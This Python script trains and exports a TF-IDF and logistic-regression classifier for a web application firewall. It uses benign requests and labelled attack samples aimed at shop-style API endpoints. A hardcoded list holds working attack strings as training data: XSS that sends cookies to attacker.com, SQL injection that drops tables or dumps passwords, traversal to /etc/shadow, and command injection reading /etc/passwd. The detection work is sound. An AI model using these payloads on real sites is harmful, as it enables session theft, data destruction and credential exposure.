"""Model training and export script for AI-WAF.

Trains character n-gram TF-IDF vectorizer and calibrated Logistic Regression
on curated benign and attack samples following the exact canonical feature representation.
Exports vectorizer.pkl, model_lr.pkl, model.pkl, calibrator.pkl, and checksums.sha256.
"""

from __future__ import annotations

import hashlib
import json
from pathlib import Path
import pickle
import random
import sys
from typing import List, Tuple

PROJECT_ROOT = Path(__file__).resolve().parent.parent
if str(PROJECT_ROOT) not in sys.path:
    sys.path.insert(0, str(PROJECT_ROOT))

import numpy as np
from sklearn.calibration import CalibratedClassifierCV
from sklearn.feature_extraction.text import TfidfVectorizer
from sklearn.linear_model import LogisticRegression
from sklearn.model_selection import train_test_split

from waf.feature_extractor import extract_text_for_tfidf
from waf.models import RequestContext
from waf.normalizer import normalize_context

PROJECT_ROOT = Path(__file__).resolve().parent.parent
MODELS_DIR = PROJECT_ROOT / "trained_models"
PAYLOADS_DIR = PROJECT_ROOT / "tests" / "payloads"


def load_payload_file(filename: str) -> List[str]:
    """Load lines from a payload file."""
    path = PAYLOADS_DIR / filename
    if not path.is_file():
        return []
    lines = [
        line.strip()
        for line in path.read_text(encoding="utf-8").splitlines()
        if line.strip() and not line.startswith("#")
    ]
    return lines


def build_request_context(
    method: str,
    path: str,
    query_string: str = "",
    body_fields: dict | None = None,
) -> RequestContext:
    """Create and normalize a RequestContext instance."""
    body_fields = body_fields or {}
    raw_body = json.dumps(body_fields).encode("utf-8") if body_fields else b""
    ctx = RequestContext(
        client_ip="192.168.1.100",
        method=method,
        path=path,
        query_string=query_string,
        headers={"host": "localhost:8080", "content-type": "application/json"},
        body_raw=raw_body,
        body_fields=body_fields,
    )
    return normalize_context(ctx)


def generate_dataset() -> Tuple[List[str], List[int]]:
    """Generate canonical TF-IDF text samples and binary labels."""
    random.seed(42)
    np.random.seed(42)

    benign_raw = load_payload_file("benign.txt")
    sqli_raw = load_payload_file("sqli.txt")
    xss_raw = load_payload_file("xss.txt")
    cmdi_raw = load_payload_file("cmdi.txt")
    traversal_raw = load_payload_file("traversal.txt")

    attack_payloads = sqli_raw + xss_raw + cmdi_raw + traversal_raw

    # Additional attack variations
    extra_attacks = [
        "<script>document.location='http://attacker.com/steal?c='+document.cookie</script>",
        "'; DROP TABLE Products; --",
        "1 UNION SELECT null, id, email, password FROM Users--",
        "../../../../../../etc/shadow",
        "|| ping -n 4 127.0.0.1",
        "&& powershell.exe -Command Invoke-WebRequest",
        "'; EXEC sp_configure 'show advanced options', 1;--",
        "<svg onload=\"fetch('http://attacker.com/leak?'+document.cookie)\">",
        "/rest/products/search?q=' UNION SELECT 1,2,3,4,5,6,7,8,9--",
        "/api/Users/1' AND (SELECT 1 FROM PG_SLEEP(5))--",
        "../../../../boot.ini",
        "<img src=invalid onerror=alert(String.fromCharCode(88,83,83))>",
        "1; system('cat /etc/passwd')",
        "/api/BasketItems?ProductId=1' OR '1'='1",
        "admin' /*!50000OR*/ 1=1#",
    ]
    attack_payloads.extend(extra_attacks)

    # Common benign paths & endpoints
    benign_endpoints = [
        "/api/Products",
        "/rest/products/search",
        "/rest/user/login",
        "/rest/user/whoami",
        "/api/Feedbacks",
        "/rest/basket/1",
        "/rest/captcha",
        "/rest/saveLoginIp",
        "/api/Cards",
        "/api/Addresss",
        "/rest/track-order",
        "/profile",
        "/about",
        "/contact",
        "/terms-of-use",
        "/privacy-policy",
        "/assets/public/images/products/apple_juice.jpg",
        "/assets/public/images/products/orange_juice.png",
        "/assets/public/images/products/eggfruit_juice.jpg",
        "/assets/public/images/carousel/1.jpg",
    ]

    benign_queries = [
        "q=apple",
        "q=banana",
        "q=juice&sort=price",
        "category=beverages&limit=10&page=1",
        "id=42",
        "id=100&ref=google",
        "sort=name&order=asc",
        "search=organic+honey",
        "filter=in_stock&min_price=5&max_price=25",
        "lang=en&theme=dark",
        "page=2&size=20",
        "view=grid&currency=USD",
    ]

    benign_bodies = [
        {"email": "customer@example.com", "password": "SecurePassword123!"},
        {"comment": "Loved the orange juice! Fresh and organic.", "rating": 5},
        {"ProductId": 1, "quantity": 2},
        {"fullName": "Jane Doe", "address": "123 Orchard Lane, Cupertino, CA", "zip": "95014"},
        {"cardNumber": "4111111111111111", "expMonth": "11", "expYear": "2027"},
        {"UserId": 1, "note": "Please leave at front door"},
        {"currentPassword": "OldPassword1!", "newPassword": "NewPassword2@"},
        {"searchQuery": "fresh cold pressed juice"},
    ]

    texts: List[str] = []
    labels: List[int] = []

    # 1. Build Benign Contexts (Label 0)
    for b in benign_raw:
        ctx = build_request_context("GET", "/rest/products/search", f"q={b}")
        texts.append(extract_text_for_tfidf(ctx))
        labels.append(0)

        ctx2 = build_request_context("POST", "/api/Feedbacks", "", {"feedback": b, "rating": 5})
        texts.append(extract_text_for_tfidf(ctx2))
        labels.append(0)

    for ep in benign_endpoints:
        for q in benign_queries[:4]:
            ctx = build_request_context("GET", ep, q)
            texts.append(extract_text_for_tfidf(ctx))
            labels.append(0)

    for body in benign_bodies:
        ctx = build_request_context("POST", "/api/submit", "", body)
        texts.append(extract_text_for_tfidf(ctx))
        labels.append(0)

    # Add more benign variations
    for i in range(150):
        ep = random.choice(benign_endpoints)
        q = random.choice(benign_queries) + f"&rnd={i}"
        ctx = build_request_context("GET", ep, q)
        texts.append(extract_text_for_tfidf(ctx))
        labels.append(0)

        body = random.choice(benign_bodies).copy()
        body["ref"] = f"order_{i}"
        ctx_post = build_request_context("POST", ep, "", body)
        texts.append(extract_text_for_tfidf(ctx_post))
        labels.append(0)

    # 2. Build Attack Contexts (Label 1)
    for atk in attack_payloads:
        # Attack in query string
        ctx_q = build_request_context("GET", "/rest/products/search", f"q={atk}")
        texts.append(extract_text_for_tfidf(ctx_q))
        labels.append(1)

        # Attack in URL path (traversal / sqli)
        ctx_p = build_request_context("GET", f"/api/Products/{atk}")
        texts.append(extract_text_for_tfidf(ctx_p))
        labels.append(1)

        # Attack in JSON body
        ctx_b = build_request_context("POST", "/rest/user/login", "", {"username": atk, "password": "password"})
        texts.append(extract_text_for_tfidf(ctx_b))
        labels.append(1)

        ctx_b2 = build_request_context("POST", "/api/Feedbacks", "", {"comment": atk, "rating": 1})
        texts.append(extract_text_for_tfidf(ctx_b2))
        labels.append(1)

    print(f"Dataset generated: Total={len(labels)}, Benign={labels.count(0)}, Malicious={labels.count(1)}")
    return texts, labels


def train_and_export():
    """Train vectorizer, logistic regression, calibrator, and save artifacts."""
    MODELS_DIR.mkdir(parents=True, exist_ok=True)
    texts, labels = generate_dataset()

    X_train_raw, X_val_raw, y_train, y_val = train_test_split(
        texts, labels, test_size=0.25, random_state=42, stratify=labels
    )

    print("Fitting character TF-IDF vectorizer (ngram 2-5)...")
    vectorizer = TfidfVectorizer(
        analyzer="char",
        ngram_range=(2, 5),
        max_features=100_000,
        sublinear_tf=True,
    )
    X_train = vectorizer.fit_transform(X_train_raw)
    X_val = vectorizer.transform(X_val_raw)

    print("Training Logistic Regression...")
    model_lr = LogisticRegression(
        C=1.0,
        max_iter=1000,
        class_weight="balanced",
        random_state=42,
    )
    model_lr.fit(X_train, y_train)

    train_acc = model_lr.score(X_train, y_train)
    val_acc = model_lr.score(X_val, y_val)
    print(f"LR Accuracy -> Train: {train_acc:.4f}, Val: {val_acc:.4f}")

    print("Calibrating classifier probabilities (sigmoid)...")
    calibrator = CalibratedClassifierCV(
        estimator=model_lr,
        method="sigmoid",
        cv="prefit",
    )
    calibrator.fit(X_val, y_val)

    # Save model artifacts
    artifacts = {
        "vectorizer.pkl": vectorizer,
        "model_lr.pkl": model_lr,
        "model.pkl": model_lr,
        "calibrator.pkl": calibrator,
    }

    checksum_lines = ["# SHA256 checksums for trained model files", "# Generated by scripts/train_and_export_models.py"]

    for filename, obj in artifacts.items():
        file_path = MODELS_DIR / filename
        with open(file_path, "wb") as f:
            pickle.dump(obj, f, protocol=pickle.HIGHEST_PROTOCOL)

        digest = hashlib.sha256(file_path.read_bytes()).hexdigest()
        checksum_lines.append(f"{digest}  {filename}")
        print(f"Saved {filename} -> SHA256: {digest}")

    checksum_file = MODELS_DIR / "checksums.sha256"
    checksum_file.write_text("\n".join(checksum_lines) + "\n", encoding="utf-8")
    print(f"Saved {checksum_file.name}")


if __name__ == "__main__":
    train_and_export()
